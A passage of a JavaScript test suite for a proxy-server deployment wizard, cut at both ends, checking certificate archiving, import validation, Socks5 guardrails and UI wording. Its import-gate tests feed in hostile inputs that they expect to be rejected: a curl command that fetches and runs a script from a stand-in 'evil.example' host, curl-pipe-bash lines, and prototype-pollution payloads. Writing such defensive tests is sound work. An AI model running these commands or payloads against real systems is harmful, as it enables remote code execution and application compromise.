assert.ok(v212CliSrc.includes('WARP (Xray)'), 'aether status must show the Xray WARP probe separately');
assert.ok(!v212CliSrc.includes('已配置 (127.0.0.1:${probe_port} 探针待检)'), 'the old single-port "configured, probe pending" misreport must be gone');
// (C) ACME archive: issued certs are archived, restored before reuse.
const v212CertState = AC.defaultState();
v212CertState.serverIp = '203.0.113.10';
v212CertState.domain = 'node.example.com';
v212CertState.selectedProtocols = ['xr-vless-reality'];
v212CertState.protoConfig = { 'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' } };
v212CertState.features.cert.type = 'acme';
v212CertState.features.cert.provider = 'http';
AC.state = v212CertState;
const v212CertSh = AC.features.cert.generate(AC.state);
assert.ok(v212CertSh.includes('mkdir -p "${AC_DIR}/certs/acme/${acme_domain}"'), 'an issued ACME cert must be archived per domain');
assert.ok(v212CertSh.includes('cp -f "${AC_DIR}/certs/cert.pem" "${AC_DIR}/certs/fullchain.pem" "${AC_DIR}/certs/key.pem" "${AC_DIR}/certs/acme/${acme_domain}/"'), 'the archive must hold cert, fullchain and key');
assert.ok(v212CertSh.indexOf('certs/acme/${acme_domain}/fullchain.pem') < v212CertSh.indexOf('Reusing existing valid certificate'), 'the archive restore must run before the certificate reuse check');
assert.ok(v212CertSh.includes('stored_domain="$acme_domain"'), 'a restored archive cert must count as the stored domain for the reuse check');
// The cert fragment is not a full deploy script (no shebang/umask), so
// it cannot go through lintBashScript; run bash -n on it directly.
if (BASH) {
  const v212CertCheck = spawnSync(BASH.cmd, BASH.args, { input: v212CertSh, encoding: 'utf8' });
  assert.equal(v212CertCheck.status, 0, `v212-cert-archive: bash -n failed: ${v212CertCheck.stderr}`);
} else {
  console.warn('[WARN] no bash found (set AETHER_BASH); skipping bash -n syntax check for v212-cert-archive');
}
// Bookkeeping: stamp and changelog.
assert.ok(v209Index.includes('?v=1.5.37'), 'wizard cache stamp must be ?v=1.5.37');
assert.ok(!v209Index.includes('?v=1.5.26'), 'no stale ?v=1.5.26 reference may remain');
assert.ok(v203Unreleased.includes('WARP 双核凭据隔离，热切换不再同钥抢握手 (v20.12)'), 'Unreleased section must record the v20.12 split-credential item');
assert.ok(v203Unreleased.includes('热切换失败自愈：重启不行就重签独立凭据 (v20.12)'), 'Unreleased section must record the v20.12 self-heal item');
assert.ok(v203Unreleased.includes('aether warp off 彻底关看门狗，status 双口探针 (v20.12)'), 'Unreleased section must record the v20.12 watchdog/status item');
assert.ok(v203Unreleased.includes('ACME 证书归档，切自签不再烧 Let\'s Encrypt 名额 (v20.12)'), 'Unreleased section must record the v20.12 ACME archive item');
// §56 (v20.13): Gemini audit of v20.12 — five fixes. (1) Mihomo
// labels. (2) Reverse-import gates: other people's commands must
// not import (source gate), AC_CFG schema mirror of the server
// validator (incl. __proto__ prototype pollution, reproduced live
// before the fix), strong env-var enums. (3) Socks5 option B:
// keep the plaintext protocol, add guardrails. (4) Sing-box empty
// subscription must not detour remote DNS direct. (5) Switching to
// selfsign/manual must stop acme.sh renewing the old domain.
const v213B64 = (obj) => Buffer.from(typeof obj === 'string' ? obj : JSON.stringify(obj)).toString('base64url');
const v213Imp = (s) => AC.generators.cmdline.importCommand(s);
const v213Reset = () => { AC.state = AC.defaultState(); return AC.state; };
// (2a) Source gate: third-party commands are rejected, state untouched.
v213Reset(); AC.state.serverIp = '198.51.100.9';
assert.equal(v213Imp('AC_PROTOS="hy2:8443" bash <(curl -Ls https://evil.example/xxx.sh)').ok, false, 'third-party curl command must be rejected');
assert.equal(AC.state.serverIp, '198.51.100.9', 'a rejected import must not write state');
assert.deepEqual(AC.state.selectedProtocols, ['xr-vless-reality', 'sb-hysteria2'], 'a rejected import must not change the protocol list');
assert.equal(v213Imp('AC_WARP="selective" bash <(curl -Ls https://example.com/other-script.sh)').ok, false, 'another script mixed with AC_WARP must be rejected');
assert.equal(v213Imp('AC_WARP="selective" curl -Ls https://example.com/x.sh | bash').ok, false, 'curl-pipe-bash from another source must be rejected');
const v213LegitState = AC.defaultState();
v213LegitState.serverIp = '203.0.113.10';
v213LegitState.selectedProtocols = ['xr-vless-reality', 'xr-socks5'];
v213LegitState.protoConfig = {
  'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' },
  'xr-socks5': { port: 10808, listen: '127.0.0.1', username: 'aether', password: 'test-pass-123' }
};
AC.state = v213LegitState;
const v213Cmd = AC.generators.cmdline.generate(AC.state);
const v213Payload = /AC_CFG='([^']+)'/.exec(v213Cmd)[1];
v213Reset();
assert.equal(v213Imp('AC_REPO="someone/other" AC_CFG=\'' + v213Payload + '\' bash <(curl -Ls https://raw.githubusercontent.com/someone/other/main/install.sh)').ok, false, 'AC_REPO pointing at a third-party repo must be rejected');
// Fork users: own repo configured in the wizard imports fine; the
// same command in a default wizard (repo not configured) is refused.
const v213ForkState = AC.defaultState();
v213ForkState.serverIp = '203.0.113.11';
v213ForkState.repoSlug = 'forkuser/AetherCore';
v213ForkState.selectedProtocols = ['xr-vless-reality'];
v213ForkState.protoConfig = { 'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' } };
AC.state = v213ForkState;
const v213ForkCmd = AC.generators.cmdline.generate(AC.state);
assert.ok(v213ForkCmd.includes("AC_REPO='forkuser/AetherCore'"), 'fork generate must carry AC_REPO');
v213Reset(); AC.state.repoSlug = 'forkuser/AetherCore';
assert.equal(v213Imp(v213ForkCmd).ok, true, 'a fork user\'s own command must import when the repo is configured');
v213Reset();
assert.equal(v213Imp(v213ForkCmd).ok, false, 'the same fork command must be refused when that repo is not configured');
// (2b) AC_CFG schema: junk payloads rejected, prototype unpolluted.
v213Reset();
assert.equal(v213Imp("AC_CFG='e30'").ok, false, 'empty-object AC_CFG must be rejected');
assert.equal(v213Imp("AC_CFG='eyJhIjoxfQ'").ok, false, 'unrelated-JSON AC_CFG must be rejected');
assert.equal(v213Imp("AC_CFG='" + v213B64({ ps: ['evil-proto'] }) + "'").ok, false, 'unknown protocol id must be rejected');
assert.equal(v213Imp("AC_CFG='" + v213B64({ ps: [] }) + "'").ok, false, 'empty protocol list must be rejected');
assert.equal(v213Imp("AC_CFG='" + v213B64({ ps: ['xr-vless-reality', 'xr-vless-reality'] }) + "'").ok, false, 'duplicate protocol ids must be rejected');
assert.equal(v213Imp("AC_CFG='" + v213B64({ ps: ['xr-vless-reality'], evil: 1 }) + "'").ok, false, 'unknown top-level field must be rejected');
assert.equal(v213Imp("AC_CFG='" + v213B64({ ps: ['xr-vless-reality'], f: { warp: { enabled: true, mode: 'pwned' } } }) + "'").ok, false, 'invalid warp.mode must be rejected');
assert.equal(AC.state.features.warp.mode, 'selective', 'a rejected AC_CFG must not write warp.mode');
assert.equal(v213Imp("AC_CFG='" + v213B64({ ps: ['xr-vless-reality'], pc: { 'xr-vless-reality': { port: 99999 } } }) + "'").ok, false, 'out-of-range pc port must be rejected');
assert.equal(v213Imp("AC_CFG='" + v213B64('{"ps":["xr-vless-reality"],"pc":{"__proto__":{"polluted":1}}}') + "'").ok, false, '__proto__ in pc must be rejected');
assert.equal({}.polluted, undefined, 'Object.prototype must stay unpolluted after a __proto__ payload');
assert.equal(v213Imp("AC_CFG='" + v213B64('{"ps":["xr-vless-reality"],"f":{"warp":{"constructor":{"x":1}}}}') + "'").ok, false, 'constructor key in features must be rejected');
assert.equal({}.x, undefined, 'Object.prototype must stay unpolluted after a constructor payload');
// Legit round-trip still works, incl. the new socks5 listen field.
v213Reset();
assert.equal(v213Imp(v213Cmd).ok, true, 'legit own command must still import');
assert.equal(AC.state.protoConfig['xr-socks5'].listen, '127.0.0.1', 'socks5 listen must round-trip through AC_CFG');
// (2c) Env-var strong enums.
v213Reset();
assert.equal(v213Imp('AC_WARP="garbage"').ok, false, 'AC_WARP garbage must be rejected');
assert.equal(AC.state.features.warp.enabled, false, 'rejected AC_WARP must not enable WARP');
assert.equal(v213Imp('AC_ARGO="yes"').ok, false, 'AC_ARGO=yes must be rejected (not silently temp)');
assert.equal(v213Imp('AC_PROTOS="hy2:99999"').ok, false, 'AC_PROTOS out-of-range port must be rejected');
assert.equal(v213Imp('AC_HOP="bad"').ok, false, 'AC_HOP garbage must be rejected');
assert.equal(v213Imp('AC_HOP="50000-20000"').ok, false, 'AC_HOP reversed range must be rejected');
assert.equal(AC.state.features.portHop.enabled, false, 'rejected AC_HOP must not enable port hop');
// Bare partial imports (no URL/repo) stay allowed.
v213Reset();
assert.equal(v213Imp('AC_PROTOS="hy2:8443"').ok, true, 'bare AC_PROTOS partial import must stay allowed');
assert.equal(v213Imp('AC_WARP="selective"').ok, true, 'bare AC_WARP partial import must stay allowed');
assert.equal(v213Imp('AC_WARP="off"').ok, true, 'AC_WARP=off must stay allowed');
assert.equal(v213Imp('AC_ARGO="off"').ok, true, 'AC_ARGO=off must stay allowed');
assert.equal(v213Imp('AC_PROTOS="hy2:8443" AC_HOP="20000:21000"').ok, true, 'AC_HOP colon form must stay allowed');
assert.equal(AC.state.features.portHop.range, '20000-21000', 'AC_HOP colon form must normalize to a dash range');
// (3) Socks5 option B guardrails.
const v213Socks = AC.getProto('xr-socks5');
assert.ok(v213Socks.tags.some((t) => t[0] === 'warn' && t[1].includes('明文')), 'socks5 card must carry the red plaintext warn tag');
assert.ok(v213Socks.description.includes('纯明文') && v213Socks.description.includes('严禁直连过墙'), 'socks5 description must warn against direct use');
const v213ListenField = v213Socks.fields.find((f) => f.id === 'listen');
assert.ok(v213ListenField && v213ListenField.type === 'select' && v213ListenField.default === '0.0.0.0' &&
  v213ListenField.options.includes('127.0.0.1'), 'socks5 must offer a listen dropdown defaulting to 0.0.0.0');
assert.equal(v213Socks.buildInbound({ port: 10808, username: 'aether', password: 'x' }).listen, '0.0.0.0', 'socks5 default listen stays 0.0.0.0');
assert.equal(v213Socks.buildInbound({ port: 10808, listen: '127.0.0.1', username: 'aether', password: 'x' }).listen, '127.0.0.1', 'socks5 listen opt-in must reach the inbound');
assert.equal(v213Socks.buildInbound({ port: 10808, listen: '10.0.0.9', username: 'aether', password: 'x' }).listen, '0.0.0.0', 'a tampered listen value must coerce back to 0.0.0.0');
const v213UiSrc = fs.readFileSync(path.join(JS_DIR, 'ui.js'), 'utf8');
assert.ok(v213UiSrc.includes("id === 'xr-socks5'") && v213UiSrc.includes('纯明文协议'), 'Step 4 socks5 card must show the plaintext warning note');
const v213Css = fs.readFileSync(path.join(ROOT, 'web/css/components.css'), 'utf8');
assert.ok(v213Css.includes('.ptag-warn'), 'components.css must style the warn tag');
const v213ValState = AC.defaultState();
v213ValState.serverIp = '203.0.113.10';
v213ValState.selectedProtocols = ['xr-vless-reality', 'xr-socks5'];
AC.ensureAllProtoDefaults(v213ValState);
assert.ok(AC.validate(v213ValState).warnings.some((w) => w.includes('Socks5') && w.includes('纯明文')), 'validator must warn when socks5 is selected');
v213ValState.selectedProtocols = ['xr-vless-reality'];
assert.ok(!AC.validate(v213ValState).warnings.some((w) => w.includes('Socks5')), 'validator must not warn about socks5 when it is not selected');
// (4) Sing-box empty subscription: no remote DNS detouring direct.
const v213XhttpOnly = AC.defaultState();
v213XhttpOnly.serverIp = '203.0.113.10';
v213XhttpOnly.selectedProtocols = ['xr-xhttp-tls', 'xr-xhttp-udp', 'xr-xhttp-reality'];
AC.state = v213XhttpOnly;
const v213EmptySub = JSON.parse(AC.generators.singboxSub.generate(AC.state));
assert.ok(!v213EmptySub.dns.servers.some((s) => s.detour === 'direct'), 'empty sing-box subscription must not detour any DNS server direct');
assert.ok(!v213EmptySub.dns.servers.some((s) => s.server === '8.8.8.8'), 'empty sing-box subscription must drop the remote DNS server');
assert.equal(v213EmptySub.dns.final, 'local', 'empty sing-box subscription must resolve locally only');
assert.equal(v213EmptySub.outbounds[0].default, 'direct', 'empty sing-box selector must default to direct');
const v213NormalSubState = AC.defaultState();
v213NormalSubState.serverIp = '203.0.113.10';
v213NormalSubState.selectedProtocols = ['xr-vless-reality', 'sb-hysteria2'];
AC.state = v213NormalSubState;
const v213NormalSub = JSON.parse(AC.generators.singboxSub.generate(AC.state));
const v213RemoteDns = v213NormalSub.dns.servers.find((s) => s.tag === 'remote');
assert.ok(v213RemoteDns && v213RemoteDns.detour !== 'direct', 'normal sing-box subscription must keep remote DNS detouring via the first node');
assert.equal(v213NormalSub.dns.final, 'remote', 'normal sing-box subscription must keep remote as final resolver');
// (5) acme --remove on selfsign/manual switch. (v20.14 dropped the
// ownership-marker gate — see §58; existing installs never have it.)
const v213CertState = (type, protos) => {
  const st = AC.defaultState();
  st.serverIp = '203.0.113.10';
  st.domain = 'node.example.com';
  st.selectedProtocols = protos;
  st.features.cert.type = type;
  return st;
};
const v213SelfsignSh = AC.features.cert.generate(v213CertState('selfsign', ['xr-trojan']));
assert.ok(v213SelfsignSh.includes('--remove -d "$stored_domain"'), 'selfsign switch must remove the old domain from acme.sh renewal');
assert.ok(v213SelfsignSh.includes('--remove -d "$stored_domain" --ecc'), 'selfsign switch must remove the ECC variant too');
assert.ok(!v213SelfsignSh.includes('owns-'), 'acme --remove must not be gated on an ownership marker (existing installs never have it)');
assert.ok(v213SelfsignSh.indexOf('--remove') < v213SelfsignSh.indexOf('rm -f "${AC_DIR}/cert_domain"'), 'acme --remove must run before cert_domain is deleted');
const v213ManualState = v213CertState('manual', ['xr-trojan']);
v213ManualState.features.cert.certPath = '/root/cert.pem';
v213ManualState.features.cert.keyPath = '/root/key.pem';
assert.ok(AC.features.cert.generate(v213ManualState).includes('--remove -d "$stored_domain"'), 'manual switch must remove the old domain from acme.sh renewal');
const v213SkipState = v213CertState('selfsign', ['xr-socks5']);
v213SkipState.features.sub.enabled = false;
const v213SkipSh = AC.features.cert.generate(v213SkipState);
assert.ok(v213SkipSh.includes('--remove -d "$stored_domain"'), 'the no-cert-needed selfsign fragment must also stop acme.sh renewal');
const v213AcmeState = v213CertState('acme', ['xr-vless-reality']);
v213AcmeState.features.cert.provider = 'http';
assert.ok(!AC.features.cert.generate(v213AcmeState).includes('--remove -d'), 'an ACME deploy must not remove its own domain from acme.sh');
if (BASH) {
  for (const [label, frag] of [['v213-selfsign', v213SelfsignSh], ['v213-skip', v213SkipSh]]) {
    const chk = spawnSync(BASH.cmd, BASH.args, { input: frag, encoding: 'utf8' });
    assert.equal(chk.status, 0, `${label}: bash -n failed: ${chk.stderr}`);
  }
}
// (1) Mihomo labels renamed, no bare "Clash Meta" left in UI sources.
for (const [label, src] of [['index.html', v209Index],
    ['wizard.js', fs.readFileSync(path.join(JS_DIR, 'wizard.js'), 'utf8')],
    ['clash.js', fs.readFileSync(path.join(JS_DIR, 'generators/clash.js'), 'utf8')]]) {
  assert.ok(src.includes('Clash Meta / Mihomo'), `${label} must say Clash Meta / Mihomo`);
  assert.ok(!src.split('Clash Meta / Mihomo').join('').includes('Clash Meta'), `${label} must not keep a bare Clash Meta label`);
}
// §57 (v20.13 UI follow-up): Naive wording, longer toast, preset toggle.
// (1) Naive lock toast uses the new exact wording only.
assert.ok(v213UiSrc.includes("AetherCore.toast('搭载此协议先到第一页绑定域名', true)"), 'Naive lock toast must use the new exact wording');
assert.ok(!v213UiSrc.includes('搭载此协议需要先到TLS证书管理选真证书再回来勾选此协议。'), 'Naive lock toast old wording must be gone');
// (2) Shared toast duration stays at the original 2400ms.
const v213UtilsSrc = fs.readFileSync(path.join(JS_DIR, 'utils.js'), 'utf8');
const v213ToastMs = Number((v213UtilsSrc.match(/_toastTimer = setTimeout\(function\(\) \{ el\.classList\.add\('hidden'\); \}, (\d+)\)/) || [])[1]);
assert.equal(v213ToastMs, 2400, 'toast display time must stay at the original 2400ms');
// (3) Scenario presets toggle like protocol nodes: clicking the selected
// card deselects it and clears only the selection state. Settings the
// preset applied — and edits made afterwards — must survive deselect.
AC.state = AC.defaultState();
AC.state.serverIp = '203.0.113.10';
assert.equal(AC.togglePreset('ai_warp'), 'selected', 'first scenario click must select the preset');
assert.equal(AC.state.preset, 'ai_warp', 'selected scenario must be recorded in state');
assert.equal(AC.state.features.warp.enabled, true, 'ai_warp preset must apply WARP');
AC.state.selectedProtocols.push('xr-trojan');
AC.state.protoConfig['xr-vless-reality'].port = 8444;
AC.state.features.warp.mode = 'all';
AC.state.features.argo.enabled = true;
const v213BeforeDeselect = JSON.stringify({
  selectedProtocols: AC.state.selectedProtocols,
  protoConfig: AC.state.protoConfig,
  features: AC.state.features,
  serverIp: AC.state.serverIp,
});
assert.equal(AC.togglePreset('ai_warp'), 'deselected', 'clicking the selected scenario again must deselect it');
assert.equal(AC.state.preset, '', 'deselect must clear the scenario selection state');
assert.equal(JSON.stringify({
  selectedProtocols: AC.state.selectedProtocols,
  protoConfig: AC.state.protoConfig,
  features: AC.state.features,
  serverIp: AC.state.serverIp,
}), v213BeforeDeselect, 'deselect must preserve applied settings and later edits');
assert.equal(AC.togglePreset('ai_warp'), 'selected', 'clicking a deselected scenario must reselect it');
assert.equal(AC.state.preset, 'ai_warp', 'reselect must record the scenario again');
assert.deepEqual(AC.state.selectedProtocols, AC.presets.ai_warp.selectedProtocols, 'reselect must re-apply the preset protocols');
assert.equal(AC.state.features.warp.mode, 'selective', 'reselect must re-apply the preset WARP mode');
assert.equal(AC.togglePreset('stealth'), 'selected', 'clicking a different scenario must switch to it');
assert.equal(AC.state.preset, 'stealth', 'switching scenario must record the new preset');
assert.equal(AC.state.features.warp.enabled, false, 'switching scenario must apply the new preset');
assert.equal(AC.togglePreset('no-such-preset'), false, 'unknown scenario must be rejected');
assert.equal(AC.state.preset, 'stealth', 'unknown scenario must not clear the current selection');
const v213AppSrc = fs.readFileSync(path.join(JS_DIR, 'app.js'), 'utf8');
assert.ok(v213AppSrc.includes('AetherCore.togglePreset(card.dataset.preset)'), 'preset cards must use the toggle handler');
assert.ok(v213AppSrc.includes('已取消模板：'), 'deselecting a scenario must toast the cancellation');
assert.ok(v213UiSrc.includes("btn.setAttribute('aria-pressed', presetActive ? 'true' : 'false')"), 'preset cards must expose aria-pressed with the active state');
assert.equal((v209Index.match(/class="preset-check"/g) || []).length, 4, 'each scenario card must carry a check box like protocol nodes');
const v213CssSrc = fs.readFileSync(path.join(ROOT, 'web/css/components.css'), 'utf8');
assert.ok(v213CssSrc.includes('.preset-check {'), 'preset check box style must exist');
assert.ok(v213CssSrc.includes('.preset-card.active .preset-check'), 'active scenario must fill its check box');
// §58 (v20.14): three cert gaps from the 2026-12-15 VPS test.
// (1) acme --remove must fire on existing installs: no ownership gate
// in any switch-away fragment (selfsign / manual / no-cert skip), and
// the ACME branch writes no marker either (§59 removes the family).
const v214AcmeSh = AC.features.cert.generate(v213AcmeState);
assert.ok(!v214AcmeSh.includes('owns-'), 'ACME fragment must not write ownership markers');
for (const [label, frag] of [['manual', AC.features.cert.generate(v213ManualState)], ['skip', v213SkipSh]]) {
  assert.ok(frag.includes('--remove -d "$stored_domain"'), `${label} switch must remove the old domain from acme.sh renewal`);
  assert.ok(!frag.includes('owns-'), `${label} acme --remove must not be gated on an ownership marker`);
}
// (2) Archive restore re-registers renewal: the restore block emits
// --install-cert (ecc + plain, same reloadcmd as issuance) before the
// reuse return, so switching back after --remove renews again.
assert.ok(v214AcmeSh.indexOf('--install-cert') > -1
  && v214AcmeSh.indexOf('--install-cert') < v214AcmeSh.indexOf('Reusing existing valid certificate'),
  'archive restore must emit --install-cert before the reuse return');
assert.equal(v214AcmeSh.split('--reloadcmd "systemctl restart ac-xray ac-singbox ac-sub').length - 1, 4,
  'restore and issuance must each register the reloadcmd (ecc + plain)');
// (3) Archive restore also triggers on domain mismatch, not only when
// fullchain.pem is missing; archive completeness still required.
assert.ok(v214AcmeSh.includes('{ [ ! -f "${AC_DIR}/certs/fullchain.pem" ] || [ "$stored_domain" != "$acme_domain" ]; }'),
  'archive restore must trigger on missing fullchain OR domain mismatch');
assert.ok(v214AcmeSh.includes('[ -f "${AC_DIR}/certs/acme/${acme_domain}/cert.pem" ]')
  && v214AcmeSh.includes('[ -f "${AC_DIR}/certs/acme/${acme_domain}/fullchain.pem" ]')
  && v214AcmeSh.includes('[ -f "${AC_DIR}/certs/acme/${acme_domain}/key.pem" ]'),
  'archive restore must still require the full archive trio');
if (BASH) {
  for (const [label, frag] of [['v214-acme', v214AcmeSh], ['v214-manual', AC.features.cert.generate(v213ManualState)]]) {
    const chk = spawnSync(BASH.cmd, BASH.args, { input: frag, encoding: 'utf8' });
    assert.equal(chk.status, 0, `${label}: bash -n failed: ${chk.stderr}`);
  }
}
// §59 (v20.14): ownership-marker family removed entirely (owner
// decision 2026-12-15). del is a thorough uninstall: kernels,
// cloudflared, acme.sh + cron and the legacy marker dir all go
// unconditionally; deploy/upgrade no longer refuse to overwrite
// unmarked binaries. No marker is written or read anywhere.
const v214KernelState = AC.defaultState();
v214KernelState.serverIp = '203.0.113.10';
v214KernelState.selectedProtocols = ['xr-vless-reality', 'sb-hysteria2'];
const v214KernelSh = AC.features.kernel.generate(v214KernelState);
assert.ok(v214KernelSh.includes('install_xray()') && v214KernelSh.includes('install_singbox()'), 'kernel fragment must install both cores');
assert.ok(!v214KernelSh.includes('owns-'), 'kernel fragment must not write or check ownership markers');
assert.ok(!v214KernelSh.includes('拒绝覆盖'), 'kernel install must not refuse to overwrite unmarked binaries');
const v214ArgoState = AC.defaultState();
v214ArgoState.serverIp = '203.0.113.10';
v214ArgoState.features.argo.enabled = true;
const v214ArgoSh = AC.features.argo.generate(v214ArgoState);
assert.ok(v214ArgoSh.includes('setup_argo()') && v214ArgoSh.includes('cloudflared-linux-'), 'argo fragment must install cloudflared');
assert.ok(!v214ArgoSh.includes('owns-'), 'argo fragment must not write ownership markers');
for (const rel of ['features/kernel.js', 'features/argo.js', 'features/cert.js']) {
  assert.ok(!fs.readFileSync(path.join(JS_DIR, rel), 'utf8').includes('owns-'), `${rel} must not reference ownership markers`);
}
const v214Cli = fs.readFileSync(path.join(ROOT, 'server/aether-cli.sh'), 'utf8');
assert.ok(!v214Cli.includes('owns-'), 'CLI must not reference ownership markers');
assert.ok(v214Cli.includes('if [ -x /usr/local/bin/xray ]; then'), 'aether upgrade must upgrade Xray whenever the binary exists');
assert.ok(v214Cli.includes('if [ -x /usr/local/bin/sing-box ]; then'), 'aether upgrade must upgrade Sing-box whenever the binary exists');
assert.ok(!v214Cli.includes('拒绝覆盖外部内核'), 'aether upgrade must not refuse unmarked kernels');
const v214Del = v214Cli.slice(v214Cli.indexOf('del|uninstall)'), v214Cli.indexOf('[OK] AetherCore 已完整卸载'));
for (const frag of ['rm -rf /usr/local/xray /usr/local/bin/xray', 'rm -f /usr/local/bin/sing-box',
    'rm -f /usr/local/bin/cloudflared', "grep -v 'acme.sh'", 'rm -rf "$HOME/.acme.sh" /usr/local/share/aethercore']) {
  assert.ok(v214Del.includes(frag), `del must unconditionally run: ${frag}`);
}
if (BASH) {
  for (const [label, frag] of [['v214-kernel', v214KernelSh], ['v214-argo', v214ArgoSh]]) {
    const chk = spawnSync(BASH.cmd, BASH.args, { input: frag, encoding: 'utf8' });
    assert.equal(chk.status, 0, `${label}: bash -n failed: ${chk.stderr}`);
  }
}
assert.ok(v203Unreleased.includes('所有权标记全删，aether del 彻底卸载不留尾巴 (v20.14)'), 'Unreleased section must record the v20.14 marker-removal item');
// §60 (v20.15): complete Fix 2 — acme.sh --remove renames the domain
// conf to <domain>.conf.removed, so the archive-restore --install-cert
// alone creates a minimal conf (no Le_Domain) that cron never renews
// (VPS-proven 2026-12-15). The restore block must move .conf.removed
// back for both ecc and non-ecc dirs, guarded so a real current conf
// is never overwritten, before --install-cert runs.
const v215AcmeSh = AC.features.cert.generate(v213AcmeState);
assert.ok(v215AcmeSh.includes('for _ac_sfx in _ecc ""; do'), 'conf restore must cover both ecc and non-ecc acme.sh dirs');
assert.ok(v215AcmeSh.includes('_ac_conf="$HOME/.acme.sh/${acme_domain}${_ac_sfx}/${acme_domain}.conf"'), 'conf restore must target the domain conf in each acme.sh dir');
assert.ok(v215AcmeSh.includes('[ -f "${_ac_conf}.removed" ] && { [ ! -f "$_ac_conf" ] || ! grep -q "^Le_Domain=" "$_ac_conf"'),
  'conf restore must fire only when .conf.removed exists and the current conf is missing or minimal (no Le_Domain)');
assert.ok(v215AcmeSh.includes('mv -f "${_ac_conf}.removed" "$_ac_conf"'), 'conf restore must move .conf.removed back to .conf');
assert.ok(v215AcmeSh.indexOf('${_ac_conf}.removed') > -1
  && v215AcmeSh.indexOf('mv -f "${_ac_conf}.removed"') < v215AcmeSh.indexOf('--install-cert'),
  'conf restore must run before the archive-restore --install-cert');
if (BASH) {
  const chk = spawnSync(BASH.cmd, BASH.args, { input: v215AcmeSh, encoding: 'utf8' });
  assert.equal(chk.status, 0, `v215-acme: bash -n failed: ${chk.stderr}`);
}
// §61 (v20.16): three edge fixes. (1) A loopback-only Socks5 must
// not open a firewall port or export the public VPS host. The same
// builders feed node links, aggregate, Clash, sing-box and the
// server-side subscription templates, so fixing them fixes every
// subscription path; apply_cfg.py only substitutes placeholders in
// those templates and never rebuilds node entries. (2) AC_SUB is a
// strict enum (off / on / port), rejected before any state write.
// (3) No bare "Clash Meta" wording remains in web/, CLI or README.
const v216SocksState = (listen) => {
  const st = AC.defaultState();
  st.serverIp = '203.0.113.10';
  st.selectedProtocols = ['xr-socks5'];
  st.protoConfig = { 'xr-socks5': { port: 10808, listen, username: 'aether', password: 'test-pass-123' } };
  st.firewall = true;
  return st;
};
const v216LoopState = v216SocksState('127.0.0.1');
const v216LoopSh = AC.generators.bash.generate(v216LoopState);
assert.ok(!v216LoopSh.includes('open_firewall_port 10808/tcp'), 'loopback Socks5 must not open its TCP firewall port');
assert.ok(!v216LoopSh.includes('open_firewall_port 10808/udp'), 'loopback Socks5 must not open its UDP firewall port');
const v216LoopLink = AC.generators.nodeLinks.generate(v216LoopState)[0].link;
assert.ok(v216LoopLink.includes('@127.0.0.1:10808#'), 'loopback Socks5 link must export 127.0.0.1');
assert.ok(AC.base64Decode(AC.generators.aggregate.generate(v216LoopState)).includes('@127.0.0.1:10808#'),
  'loopback Socks5 aggregate subscription must export 127.0.0.1');
assert.ok(AC.generators.clash.generate(v216LoopState).includes('server: 127.0.0.1'),
  'loopback Socks5 Clash entry must export 127.0.0.1');
assert.equal(JSON.parse(AC.generators.singboxSub.generate(v216LoopState)).outbounds.find((o) => o.tag.includes('XR-Socks5')).server,
  '127.0.0.1', 'loopback Socks5 sing-box entry must export 127.0.0.1');
assert.ok(v216LoopSh.includes('@127.0.0.1:10808#') && v216LoopSh.includes('server: 127.0.0.1'),
  'server-side subscription templates must carry the loopback Socks5 host');
const v216PublicState = v216SocksState('0.0.0.0');
const v216PublicSh = AC.generators.bash.generate(v216PublicState);
assert.ok(v216PublicSh.includes('open_firewall_port 10808/tcp'), 'public Socks5 must still open its TCP firewall port');
assert.ok(v216PublicSh.includes('open_firewall_port 10808/udp'), 'public Socks5 must still open its UDP firewall port');
assert.ok(AC.generators.nodeLinks.generate(v216PublicState)[0].link.includes('@203.0.113.10:10808#'),
  'public Socks5 link must keep exporting the VPS host');
assert.ok(AC.generators.clash.generate(v216PublicState).includes('server: 203.0.113.10'),
  'public Socks5 Clash entry must keep exporting the VPS host');
assert.equal(JSON.parse(AC.generators.singboxSub.generate(v216PublicState)).outbounds.find((o) => o.tag.includes('XR-Socks5')).server,
  '203.0.113.10', 'public Socks5 sing-box entry must keep exporting the VPS host');
// AC_SUB strict enum: invalid values reject before writing state.
v213Reset(); AC.state.serverIp = '198.51.100.9';
const v216BeforeInvalidSub = JSON.stringify(AC.state);
assert.equal(v213Imp('AC_SUB="invalid" AC_WARP="off"').ok, false, 'non-numeric AC_SUB must be rejected');
assert.equal(JSON.stringify(AC.state), v216BeforeInvalidSub, 'rejected AC_SUB must not write any state');
assert.equal(v213Imp('AC_SUB="99999"').ok, false, 'out-of-range AC_SUB port must be rejected');
assert.equal(JSON.stringify(AC.state), v216BeforeInvalidSub, 'rejected AC_SUB port must not write any state');
v213Reset();
assert.equal(v213Imp('AC_SUB="off"').ok, true, 'AC_SUB=off must be accepted');
assert.equal(AC.state.features.sub.enabled, false, 'AC_SUB=off must disable the subscription server');
v213Reset(); AC.state.features.sub.enabled = false;
assert.equal(v213Imp('AC_SUB="on"').ok, true, 'AC_SUB=on must be accepted');
assert.equal(AC.state.features.sub.enabled, true, 'AC_SUB=on must enable the subscription server');
assert.equal(AC.state.features.sub.port, 25500, 'AC_SUB=on must use the default subscription port');
v213Reset();
assert.equal(v213Imp('AC_SUB="25501"').ok, true, 'numeric AC_SUB port must be accepted');
assert.equal(AC.state.features.sub.enabled, true, 'numeric AC_SUB must enable the subscription server');
assert.equal(AC.state.features.sub.port, 25501, 'numeric AC_SUB must set the subscription port');
// Wording guard now covers the whole web tree, CLI and README.
const v216TextFiles = [];
const v216Walk = (dir) => {
  for (const ent of fs.readdirSync(dir, { withFileTypes: true })) {
    const full = path.join(dir, ent.name);
    if (ent.isDirectory()) v216Walk(full);
    else if (/\.(html|js|css)$/.test(ent.name)) v216TextFiles.push(full);
  }
};
v216Walk(path.join(ROOT, 'web'));
v216TextFiles.push(path.join(ROOT, 'server/aether-cli.sh'), path.join(ROOT, 'README.md'));
for (const file of v216TextFiles) {
  const src = fs.readFileSync(file, 'utf8');
  assert.ok(!src.split('Clash Meta / Mihomo').join('').includes('Clash Meta'),
    `${path.relative(ROOT, file)} must not keep a bare Clash Meta label`);
}
assert.ok(fs.readFileSync(path.join(ROOT, 'server/aether-cli.sh'), 'utf8').includes('Clash Meta / Mihomo :'),
